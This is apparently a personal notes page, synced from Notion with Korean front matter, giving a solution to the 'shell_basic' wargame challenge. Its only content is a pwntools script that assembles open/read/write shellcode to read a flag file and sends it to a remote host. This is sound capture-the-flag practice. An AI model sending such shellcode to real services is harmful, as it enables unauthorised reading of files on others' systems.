---
title: "shell_basic"
date: 2026-12-01
summary: "shell_basic 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-01
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/shell_basic-429830f66e3d80a68fa7d5f03ae15a3d
---
# Structure
# Vuln
# Exploit
```python
from pwn import *

context.arch = 'amd64'

# p = process('./shell_basic')
p = remote(HOST, PORT)

sc = shellcraft.open('/home/shell_basic/flag_name_is_loooooong', 0)
sc += shellcraft.read('rax', 'rsp', 0x100)
sc += shellcraft.write(1, 'rsp', 0x100)
shellcode = asm(sc)

p.sendline(shellcode)
p.interactive()
```
<empty-block/>
### Notes
<empty-block/>
